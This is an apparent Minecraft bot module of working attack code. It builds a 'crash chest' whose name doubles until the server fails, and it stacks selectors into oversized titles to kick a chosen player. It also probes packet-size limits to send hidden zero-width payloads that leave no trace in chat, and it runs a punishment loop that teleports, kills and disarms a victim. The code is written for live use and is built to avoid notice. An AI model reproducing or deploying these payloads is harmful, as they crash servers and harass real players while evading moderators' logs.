'use strict';

const { uuidSelector, uuidSupported } = require('./minecraft/tellraw');

// Shared by the two crash commands: `crashchest` builds the block, and
// `servercrash scoreboard` points a sidebar display name at it. `servercrash
// destroy` builds the same chest and then breaks it with setblock's destroy
// mode instead.
const COMMAND_LIMIT = 32000;

// A command written into a core block runs on the next tick, so a step that
// reads what the previous one wrote leaves it a tick to land. 100ms is two
// ticks: enough for the block entity to be updated, short enough that the whole
// build is a handful of them instead of the reference script's ~27 seconds.
const STEP_MS = 100;
const DEFAULT_DOUBLINGS = 6;
// Each doubling is one tick and one more copy of everything already there; past
// ten the value is already gigabytes and the server is gone well before it.
const MAX_DOUBLINGS = 10;
// The buildable world, so a typo cannot ask for a chest at 40 million.
const WORLD_LIMIT = 30000000;
const MIN_Y = -64;
const MAX_Y = 320;

// The chest's CustomName is seeded in one command, then doubled by appending it
// to itself. Every ideograph is three bytes in UTF-8, so the same command
// length carries three times the bytes an ASCII filler would: the crash packet
// reaches its 8 MiB ceiling with fewer doublings, which is fewer ticks spent
// waiting for the block entity to grow.
const SEED_LENGTH = 30000;
const BYTES_PER_CHAR = 3;
const CJK_FIRST = 0x4e00;
const CJK_LAST = 0x9fff;

// One particle command aimed at the player in `{t}`, carrying the count from
// `{n}`: `/particle ... <count> force <viewers>` is delivered to that viewer
// alone, and the count is not clamped before it reaches the packet. The helper
// clamps whatever a caller passes.
const KICK_TEMPLATE = 'execute at {t} run particle minecraft:flame ~ ~ ~ 0 0 0 0 {n} force {t}';
const KICK_DEFAULT = 2e9;

// The `kick` payload, aimed at `{t}` instead of `@a`: the same method
// `servercrash title` uses, because that is the one that actually kicks. Every
// entry in the title's `extra` is an entity selector, and the server resolves
// each of them when it serialises the title for the target's connection - so
// what leaves is megabytes, on that player's connection alone. Nested components
// were tried and did nothing: the title command's JSON is parsed with a nesting
// limit, so a component hundreds of levels deep is refused before it is sent.
const SELECTOR_COMPONENT = '{"selector":"@e[limit=100]"}';
const TITLE_HEAD = 'title {t} title {"text":"phantomSLAY","color":"#ffccee","extra":[';
const SUBTITLE_HEAD = 'title {t} subtitle {"text":"phantomSLAY","color":"#ffccee","extra":[';
// Selectors in the stack, the count `servercrash title` defaults to.
const TITLE_DEFAULT = 900;
const TITLE_MAX = 5000;

// The kick title/chat payloads repeat every five seconds for a targeted player.
const CHAT_METHOD_INTERVAL_MS = 5000;

// Every punishment title is re-applied twice a second so a respawn or a world
// change cannot leave the screen clear.
const TITLE_INTERVAL_MS = 500;

// The teleport spam: the victim is bounced between the end and the nether, both
// at the world border's corner and the y the teleport exploit lands on, ten
// times a second.
//
// Each hop goes through Essentials' `tppos`, not `execute in ... run tp`: the
// server drops the compound command, so the victim never moved. `tppos` takes
// the world as its last argument, so one plain command does the whole hop, and
// the player sees the same `Teleporting...` line the exploit showed. Two worlds
// on each turn means the victim is never left standing anywhere: the end
// hop and the nether hop each undo the other.
const TELEPORT_INTERVAL_MS = 100;
// 30M is the edge of the buildable world on both axes - the corner, well past
// the border - and a teleport is not bound by the height limit, so -20M is far
// under the void.
const TELEPORT_X = 30000000;
const TELEPORT_Y = -20000000;
const TELEPORT_Z = 30000000;
// The Bukkit world names, as Essentials resolves them.
const NETHER_WORLD = 'world_nether';
const END_WORLD = 'world_the_end';

function tpposCommand(target, world, vanillaWorld) {
    // A selector is resolved by the server, not by Essentials, which only knows
    // player names: those keep the vanilla form.
    if (target.startsWith('@')) {
        return `execute in minecraft:${vanillaWorld} run minecraft:tp ${target} ${TELEPORT_X} ${TELEPORT_Y} ${TELEPORT_Z}`;
    }
    return `essentials:tppos ${target} ${TELEPORT_X} ${TELEPORT_Y} ${TELEPORT_Z} ${world}`;
}

function targetedTeleport(name) {
    const target = String(name || '').trim();
    if (!target) return null;
    return tpposCommand(target, NETHER_WORLD, 'the_nether');
}

function targetedEndTeleport(name) {
    const target = String(name || '').trim();
    if (!target) return null;
    return tpposCommand(target, END_WORLD, 'the_end');
}

// The same target the private replies use: `@p[nbt={UUID:uuid("...")}]`. A name
// can be a nick or a renamed profile, and a command sent to that name reaches
// nobody; the account uuid never changes. A value that is not a uuid, or a
// server too old for `uuid()`, keeps the name it was given.
const BARE_UUID = /^[0-9a-f]{8}-?[0-9a-f]{4}-?[0-9a-f]{4}-?[0-9a-f]{4}-?[0-9a-f]{12}$/i;

function kickTargetFor(bot, player) {
    const name = String(player?.name || player?.username || player || '').trim();
    const uuid = String(player?.uuid || '').trim();
    if (!uuid || !BARE_UUID.test(uuid)) return name || null;
    const version = bot?.client?.version || bot?.version || null;
    if (version && !uuidSupported(version)) return name || null;
    return uuidSelector(uuid);
}

// One turn of the kick payload: the nether teleport, the end teleport, a kill,
// an empty barrier in the mainhand and reach set to 0. The teleports undo each
// other so the victim never stands anywhere, and the kill ends a client that
// the teleports alone left alive. The item and the attribute go with every
// pass because a respawn puts back a normal hand and a normal reach.
const HAND_ITEM = 'item replace entity {t} weapon.mainhand with ' +
    '{components:{"minecraft:equippable":{camera_overlay:"minecraft:misc/enchanted_glint_entity",' +
    'slot:"mainhand"},"minecraft:item_model":"minecraft:air"},count:1,id:"minecraft:barrier"}';
const HAND_RANGE = 'attribute {t} minecraft:block_interaction_range base set 0';
const KILL = 'minecraft:kill {t}';

// The teleport hop needs a name Essentials can resolve: a uuid selector or a
// renamed profile makes Essentials (or the server) drop the command, so the
// victim never moved. The kill and the hand commands still aim at the account
// selector, which reaches the player whatever they are called.
function punishPayload(target, tpTarget = null) {
    const t = String(target || '').trim();
    if (!t) return [];
    const tp = String(tpTarget || t).trim() || t;
    return [
        tpposCommand(tp, NETHER_WORLD, 'the_nether'),
        tpposCommand(tp, END_WORLD, 'the_end'),
        KILL.replaceAll('{t}', t),
        HAND_ITEM.replaceAll('{t}', t),
        HAND_RANGE.replaceAll('{t}', t)
    ];
}

// The name Essentials' tppos can actually teleport: the account name behind a
// nick or a renamed profile, never a selector. Falls back to the shown name when
// no account is known.
function tpTargetFor(bot, player) {
    const name = String(player?.name || player?.username || player || '').trim();
    if (!name) return null;
    let target = name;
    if (bot && typeof bot.accountFor === 'function') {
        try {
            const resolved = bot.accountFor(name, player?.uuid || null);
            if (resolved) target = String(resolved).trim() || name;
        } catch {
            target = name;
        }
    }
    if (!/^[A-Za-z0-9_]{1,16}$/.test(target)) return name;
    return target;
}

function targetedKick(name, count) {
    const target = String(name || '').trim();
    if (!target) return null;
    const requested = Number(count);
    const value = Number.isFinite(requested) && requested > 0
        ? Math.min(Math.floor(requested), KICK_DEFAULT)
        : KICK_DEFAULT;
    return KICK_TEMPLATE.replaceAll('{t}', target).replaceAll('{n}', String(value));
}

// The `kick` title, aimed at one name: the title and its subtitle, as the two
// commands that carry them. Each selector costs its own length, so the stack is
// clamped to what still fits one core command: core.run() slices at 32000
// characters, which would cut the component into invalid JSON. Each slot is its
// own command, so each gets the whole limit.
function targetedTitle(name, count) {
    const target = String(name || '').trim();
    if (!target) return null;

    const heads = [TITLE_HEAD, SUBTITLE_HEAD].map(head => head.replaceAll('{t}', target));
    const requested = Math.floor(Number(count));
    const asked = Number.isFinite(requested) && requested > 0
        ? Math.min(requested, TITLE_MAX)
        : TITLE_DEFAULT;
    const per = SELECTOR_COMPONENT.length + 1;
    // The head's own array and component are closed after the stack.
    const fits = Math.min(...heads.map(head => Math.floor((COMMAND_LIMIT - head.length - 2) / per)));
    const value = Math.min(asked, fits);
    if (value < 1) return null;

    const stack = new Array(value).fill(SELECTOR_COMPONENT).join(',');
    return heads.map(head => `${head}${stack}]}`);
}

// The same title without its subtitle: `kick` sends only the main title.
function targetedMainTitle(name, count) {
    const titles = targetedTitle(name, count);
    return titles ? [titles[0]] : null;
}

const sleep = ms => new Promise(resolve => setTimeout(resolve, ms));
function chineseSeed(length = SEED_LENGTH) {
    const span = CJK_LAST - CJK_FIRST + 1;
    let out = '';
    for (let i = 0; i < length; i++) {
        out += String.fromCharCode(CJK_FIRST + Math.floor(Math.random() * span));
    }
    return out;
}

// Directly above the core's own area: that chunk is loaded because the core
// works in it, and the spot is clear of the blocks the core runs commands in.
function chestPosition(bot) {
    const core = bot?.core;
    if (core?.origin && core.origin.x !== null && Number.isFinite(core.size)) {
        return { x: core.origin.x, y: core.origin.y + core.size, z: core.origin.z };
    }
    const position = bot?.position;
    if (position && Number.isFinite(position.x) && Number.isFinite(position.y) && Number.isFinite(position.z)) {
        return { x: Math.floor(position.x), y: Math.floor(position.y) + 2, z: Math.floor(position.z) };
    }
    return null;
}

// `[x y z] [doublings]` picks the spot; anything shorter than three numbers is
// just a doubling count and the spot is worked out from the core. Returns null
// when three arguments were given but they are not a place in the world.
function parseChestArgs(args) {
    const list = [...args];
    if (list.length < 3) return { position: null, rest: list };

    const coords = list.slice(0, 3).map(value => Number(value));
    const valid = coords.every(value => Number.isInteger(value)) &&
        Math.abs(coords[0]) <= WORLD_LIMIT && Math.abs(coords[2]) <= WORLD_LIMIT &&
        coords[1] >= MIN_Y && coords[1] <= MAX_Y;
    if (!valid) return null;

    return { position: { x: coords[0], y: coords[1], z: coords[2] }, rest: list.slice(3) };
}

function clampDoublings(value, fallback = DEFAULT_DOUBLINGS) {
    const requested = parseInt(value, 10);
    const doublings = Number.isFinite(requested) ? requested : fallback;
    return Math.max(0, Math.min(doublings, MAX_DOUBLINGS));
}

// Puts the chest down and grows its name. Every step waits a tick for the last
// one's block entity update, so the doublings read what they are meant to.
// Returns the character count the name reached, or an error to hand the caller.
async function buildCrashChest(ctx, position, doublings) {
    const at = `${position.x} ${position.y} ${position.z}`;

    // One command seeds the whole string: the seed is as long as a core
    // command can be, so no book, no inventory and no per-page copies.
    const merge = `data merge block ${at} {CustomName:{text:"",extra:["${chineseSeed()}"]}}`;
    if (merge.length > COMMAND_LIMIT) return { ok: false, error: 'The seed does not fit one core command.' };

    if (!ctx.run(`setblock ${at} minecraft:air`)) return { ok: false, error: 'The core could not clear the spot.' };
    await sleep(STEP_MS);

    if (!ctx.run(`setblock ${at} minecraft:chest`)) return { ok: false, error: 'The core could not place the chest.' };
    await sleep(STEP_MS);

    if (!ctx.run(merge)) return { ok: false, error: 'The core could not write the chest name.' };
    await sleep(STEP_MS);

    // Appending the component to itself doubles it; each one has to see the
    // last one's result, so they go one tick apart.
    for (let i = 0; i < doublings; i++) {
        if (!ctx.run(`data modify block ${at} CustomName.extra append from block ${at} CustomName`)) {
            return { ok: false, error: `The core stopped after ${i} doubling(s).`, at };
        }
        await sleep(STEP_MS);
    }

    // Remembered for `servercrash scoreboard` and `servercrash destroy`, which
    // then need no arguments.
    ctx.bot.crashChest = position;

    return { ok: true, at, chars: SEED_LENGTH * 2 ** doublings };
}

// ---------------------------------------------------------------------------
// Oversized silent title, aimed at one player.
//
// A component built from a storage string is resolved server-side, so one short
// command produces a packet far past the encoder's 8 MiB ceiling. Past that
// ceiling the server does not close the connection - it skips the packet - so
// the size that kicks is the largest one it still delivers, not the largest one
// it can build. Nothing reports the result, so the bot measures the ceiling on
// its own connection first: a size that arrives proves every smaller size
// arrives, so the ceiling is a binary search between a floor that must work and
// a start that is past anything worth finding. No server-specific number is
// assumed; the search finds whatever the server in front of it will actually
// send, in ~9 probes instead of a walk down from the top.
//
// The delivery is a title packet, not a chat message: the component never enters
// the chat log, the chat relay, or another player's chat screen, and the title
// itself draws as an empty line while the packet carries the bytes. The payload
// is written with zero-advance characters instead of filler: every character is
// three bytes in UTF-8, so a 16,000-character seed is ~47 KB - small enough to
// arrive on its own (some servers refuse any single string past 65,536 bytes,
// which is why the seed is not bigger), and stacked refs multiply it from there.
const CHAT_STORAGE = 'vbot:kick';
const CHAT_SEED_LENGTH = 16000;
const ZW_PAD = [0x200b, 0x200c, 0x200d, 0x2060, 0xfeff];
// A command block takes 32,500 characters and core.run() slices at 32,000.
// 420 refs of a 16,000-character string is ~18 MB, past any ceiling found so far.
const CHAT_START_REFS = 420;
// The size assumed to arrive on any server: ~1.1 MB.
const CHAT_MIN_REFS = 24;
// One probe waits this long for its packet. A delivered payload is megabytes
// and arrives on the next tick; the timeout only costs time on the misses.
const CHAT_PROBE_MS = 2500;
// Anything under this is the bot's own status reply, not the payload.
const CHAT_PROBE_FLOOR = 100000;
// Shots at the target once the size is known: the first one is the kick, the
// rest cover a client that survived the first because it was still loading.
const CHAT_SHOTS = 3;
const CHAT_SHOT_GAP_MS = 800;
// The size found by a kick is remembered per server and protocol version: the
// search costs ~9 probes, and the same limit is still there the next time. The
// remembered number is only a hint - it is sent once as a delivery check and the
// binary search runs again when the server no longer takes it.
const CHAT_REF_KEY = 'chat_title';

function zeroWidthSeed(length = CHAT_SEED_LENGTH) {
    let out = '';
    for (let i = 0; i < length; i++) {
        out += String.fromCharCode(ZW_PAD[Math.floor(Math.random() * ZW_PAD.length)]);
    }
    return out;
}

function chatSeedCommand(length = CHAT_SEED_LENGTH, storage = CHAT_STORAGE) {
    return `data merge storage ${storage} {blob:"${zeroWidthSeed(length)}"}`;
}

function chatTellraw(target, refs, storage = CHAT_STORAGE) {
    const ref = `{"nbt":"blob","storage":"${storage}"}`;
    const stack = new Array(Math.max(1, refs)).fill(ref).join(',');
    return `tellraw ${target} {"text":"","extra":[${stack}]}`;
}

// The hidden delivery: the same stack of storage references, but as a subtitle.
// The title command resolves each reference when it serialises the packet for
// the target's connection, and a subtitle never enters chat: no line in the log,
// no relay, nothing another player can see. The text is empty, so a client that
// survives the packet draws nothing while the component carries the bytes.
function chatTitle(target, refs, storage = CHAT_STORAGE) {
    const ref = `{"nbt":"blob","storage":"${storage}"}`;
    const stack = new Array(Math.max(1, refs)).fill(ref).join(',');
    return `title ${target} subtitle {"text":"","extra":[${stack}]}`;
}

// The key a remembered size is stored under: a different protocol version is a
// different packet ceiling, so it starts over rather than reusing the old one.
function chatRefKey(bot, tellraw = false) {
    const version = bot?.client?.version || bot?.version || 'unknown';
    return `${tellraw ? 'chat_tellraw' : 'chat_title'}:${version}`;
}

// The ref count this server delivered last time, or 0 when there is none yet.
// `kick` shows it in its greeting; `chatKick` uses it to skip the search.
function rememberedChatRefs(ctx, tellraw = false) {
    const bot = ctx?.bot;
    const store = ctx?.store;
    if (!bot?.id || typeof store?.getPayloadSize !== 'function') return 0;
    try {
        const refs = Math.floor(Number(store.getPayloadSize(bot.id, chatRefKey(bot, tellraw))));
        return Number.isFinite(refs) && refs >= CHAT_MIN_REFS ? refs : 0;
    } catch {
        return 0;
    }
}

// The largest ref count this server still delivers, found on the bot's own
// connection. A size that arrives proves every smaller size arrives too, so the
// search is a binary one: ~9 probes between the floor and the start instead of a
// walk down from the top. A known size is checked first: it is one probe when it
// still works, and the search when it does not. Returns 0 when nothing arrived
// even at the floor.
async function probeChatRefs(ctx, { startRefs = CHAT_START_REFS, probeMs = CHAT_PROBE_MS, knownRefs = 0, tellraw = false, storage = CHAT_STORAGE } = {}) {
    const client = ctx.bot?.client;
    const name = ctx.bot?.server?.username;
    if (!client || !name) return 0;

    const events = tellraw
        ? ['chat', 'system_chat', 'player_chat', 'profileless_chat', 'disguised_chat']
        : ['set_title_text'];
    const commandFor = refs => (tellraw ? chatTellraw(name, refs, storage) : chatTitle(name, refs, storage));

    const arrives = refs => new Promise(resolve => {
        let settled = false;
        const onPacket = packet => {
            if (JSON.stringify(packet).length >= CHAT_PROBE_FLOOR) finish(true);
        };
        const finish = value => {
            if (settled) return;
            settled = true;
            clearTimeout(timer);
            for (const event of events) client.removeListener(event, onPacket);
            resolve(value);
        };
        const timer = setTimeout(() => finish(false), probeMs);
        for (const event of events) client.on(event, onPacket);
        if (!ctx.run(commandFor(refs))) finish(false);
    });

    let lo = CHAT_MIN_REFS;
    let hi = Math.max(lo, Math.floor(startRefs));

    // A remembered size skips the search, but it is never fired blind: one
    // delivery check on this connection decides whether it can be used.
    const known = Math.floor(Number(knownRefs) || 0);
    if (known >= lo && await arrives(known)) return known;

    if (!await arrives(lo)) return 0;

    let best = lo;
    while (lo < hi) {
        const mid = Math.ceil((lo + hi) / 2);
        if (mid === lo) break;
        if (await arrives(mid)) {
            best = mid;
            lo = mid;
        } else {
            hi = mid - 1;
        }
    }
    return best;
}

// One permanent payload per bot and method: the seed is calculated and written
// once, the size is taken once from what the server kept (or the start size),
// and the command for each target is built once and reused forever. Nothing is
// probed and nothing is recalculated.
function fixedChatPayload(ctx, target, { tellraw = false } = {}) {
    const name = String(target || '').trim();
    if (!name) return { ok: false, error: 'No target named.' };
    const bot = ctx.bot;
    const core = bot?.core;
    if (!core?.ready) return { ok: false, error: 'Core is not ready.' };

    const kind = tellraw ? 'chat' : 'title';
    const cache = bot.chatPayloads && typeof bot.chatPayloads === 'object'
        ? bot.chatPayloads
        : (bot.chatPayloads = {});
    let entry = cache[kind];
    if (!entry) {
        const storage = `vbot:${kind}${Math.random().toString(36).slice(2, 10)}`;
        const seed = chatSeedCommand(CHAT_SEED_LENGTH, storage);
        if (seed.length > COMMAND_LIMIT) {
            return { ok: false, error: 'The payload seed does not fit one core command.' };
        }
        if (!ctx.run(seed)) return { ok: false, error: 'The core could not write the payload seed.' };
        const refs = rememberedChatRefs(ctx, tellraw) || CHAT_START_REFS;
        entry = cache[kind] = { storage, refs, commands: new Map() };
    }

    let command = entry.commands.get(name);
    if (!command) {
        command = tellraw
            ? chatTellraw(name, entry.refs, entry.storage)
            : chatTitle(name, entry.refs, entry.storage);
        entry.commands.set(name, command);
    }
    return {
        ok: true,
        command,
        refs: entry.refs,
        chars: entry.refs * CHAT_SEED_LENGTH,
        bytes: entry.refs * CHAT_SEED_LENGTH * BYTES_PER_CHAR,
        storage: entry.storage
    };
}

// Seeds the storage string, finds the size, and fires it at `target`. Returns
// the ref count used and the character count it carries, or an error to hand
// back to the caller.
async function chatKick(
    ctx,
    target,
    { startRefs = CHAT_START_REFS, probeMs, shots = CHAT_SHOTS, knownRefs = null, tellraw = false } = {}
) {
    const name = String(target || '').trim();
    if (!name) return { ok: false, error: 'No player named.' };

    // A bot may carry its own probe window: a server that answers slowly needs a
    // longer one, and a caller that already knows the size needs none.
    const wait = Number.isFinite(probeMs) ? probeMs : (ctx.bot?.chatProbeMs ?? CHAT_PROBE_MS);

    const core = ctx.bot?.core;
    if (!core?.ready) return { ok: false, error: 'Core is not ready.' };

    // A fresh storage name per kick so two kicks never share (or overwrite)
    // each other's payload, and no predictable name is left sitting on the
    // server for anyone to read.
    const storage = `vbot:${Math.random().toString(36).slice(2, 10)}`;

    const seed = chatSeedCommand(CHAT_SEED_LENGTH, storage);
    if (seed.length > COMMAND_LIMIT) return { ok: false, error: 'The payload seed does not fit one core command.' };
    if (!ctx.run(seed)) return { ok: false, error: 'The core could not write the payload seed.' };
    await sleep(STEP_MS);

    // The probe and the shots both put megabytes on this connection when the
    // target is the bot itself or a selector that includes it; none of that is
    // chat, so the relay never sees it.
    ctx.bot.payloadQuiet = true;
    try {
        const remembered = knownRefs === null
            ? rememberedChatRefs(ctx, tellraw)
            : Math.max(0, Math.floor(Number(knownRefs) || 0));
        const refs = await probeChatRefs(ctx, { startRefs, probeMs: wait, knownRefs: remembered, tellraw, storage });
        if (!refs) {
            return { ok: false, error: 'No size reached the bot; the server drops the payload at every size tried.' };
        }

        // What worked is kept, so the next kick on this server checks one size
        // instead of searching for it again.
        if (ctx.bot?.id && typeof ctx.store?.setPayloadSize === 'function') {
            try {
                ctx.store.setPayloadSize(ctx.bot.id, chatRefKey(ctx.bot, tellraw), refs);
            } catch {
                // memory is an optimisation; a failed write must not lose the kick
            }
        }

        const shotCommand = tellraw ? chatTellraw(name, refs, storage) : chatTitle(name, refs, storage);
        for (let shot = 0; shot < shots; shot += 1) {
            if (!ctx.run(shotCommand)) {
                return { ok: false, error: `The core stopped after ${shot} shot(s).`, refs };
            }
            if (shot + 1 < shots) await sleep(CHAT_SHOT_GAP_MS);
        }

        return {
            ok: true,
            refs,
            chars: refs * CHAT_SEED_LENGTH,
            bytes: refs * CHAT_SEED_LENGTH * BYTES_PER_CHAR,
            storage,
            // True when the remembered size was delivered as-is: the caller can
            // say so instead of pretending it searched.
            cached: remembered > 0 && refs === remembered
        };
    } finally {
        // A packet from the last shot can still be in flight.
        await sleep(300);
        // Drop the payload from the server now that it has been delivered, so
        // nothing is left sitting in storage for the next kick (or anyone else)
        // to read.
        try { ctx.run(`data remove storage ${storage}`); } catch { /* best effort */ }
        ctx.bot.payloadQuiet = false;
    }
}

module.exports = {
    chineseSeed,
    SELECTOR_COMPONENT,
    chestPosition,
    parseChestArgs,
    clampDoublings,
    buildCrashChest,
    chatKick,
    fixedChatPayload,
    CHAT_METHOD_INTERVAL_MS,
    probeChatRefs,
    rememberedChatRefs,
    chatRefKey,
    CHAT_REF_KEY,
    chatSeedCommand,
    chatTellraw,
    chatTitle,
    zeroWidthSeed,
    CHAT_SEED_LENGTH,
    CHAT_START_REFS,
    CHAT_MIN_REFS,
    CHAT_SHOTS,
    targetedKick,
    targetedMainTitle,
    targetedTitle,
    TITLE_DEFAULT,
    TITLE_MAX,
    TITLE_INTERVAL_MS,
    TELEPORT_INTERVAL_MS,
    TELEPORT_X,
    TELEPORT_Y,
    TELEPORT_Z,
    NETHER_WORLD,
    END_WORLD,
    targetedTeleport,
    targetedEndTeleport,
    punishPayload,
    tpTargetFor,
    kickTargetFor,
    HAND_ITEM,
    HAND_RANGE,
    KILL,
    SEED_LENGTH,
    BYTES_PER_CHAR,
    COMMAND_LIMIT,
    STEP_MS,
    DEFAULT_DOUBLINGS,
    MAX_DOUBLINGS
};
